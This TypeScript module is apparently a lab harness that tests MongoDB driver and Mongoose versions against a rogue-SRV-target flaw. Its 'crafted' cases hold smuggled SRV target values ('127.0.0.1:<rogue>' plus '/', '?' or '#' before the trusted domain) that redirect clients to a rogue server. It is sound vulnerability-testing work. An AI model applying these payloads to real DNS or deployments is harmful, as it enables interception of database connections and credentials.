import { createRequire } from 'node:module';
import { EXPECTED_DOMAIN, MARKER_DB, type Lab } from './lab.js';

const require = createRequire(import.meta.url);

export interface DriverUnderTest {
  /** Exact npm version of the `mongodb` package. */
  version: string;
  /** Package name it is installed under (npm alias) or a module path. */
  module: string;
  note: string;
  /** Connects through Mongoose instead of the raw driver. */
  viaMongoose?: boolean;
}

export const DRIVERS: DriverUnderTest[] = [
  { version: '6.20.0', module: 'mongoose-8', note: 'mongoose 8.24.15 itself (its own nested mongodb ~6.20.0)', viaMongoose: true },
  { version: '6.20.0', module: 'mongodb-620', note: 'pinned by mongoose 8.x (~6.20.0)' },
  { version: '6.22.0', module: 'mongodb-622', note: 'latest 6.x' },
  { version: '7.7.0', module: 'mongodb-770', note: 'last release before the fix' },
  { version: '7.8.0', module: 'mongodb-780', note: 'first fixed release' },
  { version: '7.10.1', module: 'mongodb-7101', note: 'latest 7.x (mongoose 9 uses ~7.9+)' },
  { version: '8.0.0', module: 'mongodb-800', note: 'latest major, Node >=22.24' },
];

export type CaseKind = 'control' | 'crafted' | 'workaround';

export interface Case {
  id: string;
  kind: CaseKind;
  describe: string;
  /** Builds the URI and installs DNS answers for this case. */
  prepare(lab: Lab): string;
}

const srvName = (host: string) => `_mongodb._tcp.${host}`;

function crafted(id: string, separator: string): Case {
  return {
    id,
    kind: 'crafted',
    describe: `SRV target "127.0.0.1:<rogue>${separator}.${EXPECTED_DOMAIN}" (ends in the expected domain)`,
    prepare(lab) {
      const host = `${id}.${EXPECTED_DOMAIN}`;
      lab.dns.setSrv(srvName(host), [{ target: `127.0.0.1:${lab.roguePort}${separator}.${EXPECTED_DOMAIN}`, port: 27017 }]);
      return `mongodb+srv://${host}/app?tls=false`;
    },
  };
}

export const CASES: Case[] = [
  {
    id: 'control-srv',
    kind: 'control',
    describe: `honest SRV target db1.${EXPECTED_DOMAIN}:<legit>`,
    prepare(lab) {
      const host = `control.${EXPECTED_DOMAIN}`;
      lab.dns.setSrv(srvName(host), [{ target: `db1.${EXPECTED_DOMAIN}`, port: lab.legitPort }]);
      return `mongodb+srv://${host}/app?tls=false`;
    },
  },
  crafted('crafted-slash', '/'),
  crafted('crafted-query', '?'),
  crafted('crafted-hash', '#'),
  {
    id: 'workaround-hostlist',
    kind: 'workaround',
    describe: 'plain mongodb:// host list (advisory workaround), no SRV lookup',
    prepare(lab) {
      return `mongodb://db1.${EXPECTED_DOMAIN}:${lab.legitPort}/app`;
    },
  },
];

export type Outcome = 'legit' | 'rogue' | 'rejected' | 'unreachable';

export interface CaseResult {
  driver: string;
  module: string;
  case: string;
  kind: CaseKind;
  outcome: Outcome;
  /** Error name + message for rejected/unreachable. */
  detail: string;
  /** New TCP connections the rogue mongod accepted during this case. */
  rogueConnections: number;
  srvQueries: number;
  ms: number;
}

interface MinimalClient {
  connect(): Promise<unknown>;
  db(name: string): { collection(n: string): { findOne(q: object): Promise<{ name?: string } | null> } };
  close(): Promise<void>;
}

interface MinimalMongoose {
  createConnection(uri: string, opts: object): {
    asPromise(): Promise<unknown>;
    getClient(): MinimalClient;
    close(force?: boolean): Promise<void>;
  };
}

const CLIENT_OPTIONS = { serverSelectionTimeoutMS: 2500, connectTimeoutMS: 2000 };

async function whoAmI(driver: DriverUnderTest, uri: string, lab: Lab): Promise<string | undefined> {
  if (driver.viaMongoose) {
    const mongoose = require(driver.module) as MinimalMongoose;
    const conn = mongoose.createConnection(uri, { ...CLIENT_OPTIONS, lookup: lab.lookup });
    try {
      await conn.asPromise();
      const doc = await conn.getClient().db(MARKER_DB).collection('whoami').findOne({ _id: 'server' });
      return doc?.name;
    } finally {
      await conn.close(true).catch(() => undefined);
    }
  }
  const { MongoClient } = require(driver.module) as { MongoClient: new (uri: string, opts: object) => MinimalClient };
  const client = new MongoClient(uri, { ...CLIENT_OPTIONS, lookup: lab.lookup });
  try {
    await client.connect();
    const doc = await client.db(MARKER_DB).collection('whoami').findOne({ _id: 'server' });
    return doc?.name;
  } finally {
    await client.close().catch(() => undefined);
  }
}

function describeError(err: unknown): string {
  if (err instanceof Error) return `${err.name}: ${err.message.split('\n')[0]}`;
  return String(err);
}

/** Server selection timeouts mean "the driver tried and found nothing", anything thrown earlier is a refusal. */
function isSelectionTimeout(err: unknown): boolean {
  return err instanceof Error && err.name === 'MongoServerSelectionError';
}

export async function runCase(lab: Lab, driver: DriverUnderTest, c: Case): Promise<CaseResult> {
  const uri = c.prepare(lab);
  const queriesBefore = lab.dns.queries.length;
  const rogueBefore = await lab.rogueConnectionsCreated();
  const started = performance.now();
  let outcome: Outcome;
  let detail = '';
  try {
    const name = await whoAmI(driver, uri, lab);
    outcome = name === 'rogue' ? 'rogue' : name === 'legit' ? 'legit' : 'unreachable';
    detail = `marker=${String(name)}`;
  } catch (err) {
    outcome = isSelectionTimeout(err) ? 'unreachable' : 'rejected';
    detail = describeError(err);
  }
  const ms = Math.round(performance.now() - started);
  // Our serverStatus call itself does not open new connections (pool is warm), so the delta is the driver's.
  const rogueConnections = (await lab.rogueConnectionsCreated()) - rogueBefore;
  const srvQueries = lab.dns.queries.slice(queriesBefore).filter((q) => q.startsWith('SRV ')).length;
  return { driver: driver.version, module: driver.module, case: c.id, kind: c.kind, outcome, detail, rogueConnections, srvQueries, ms };
}
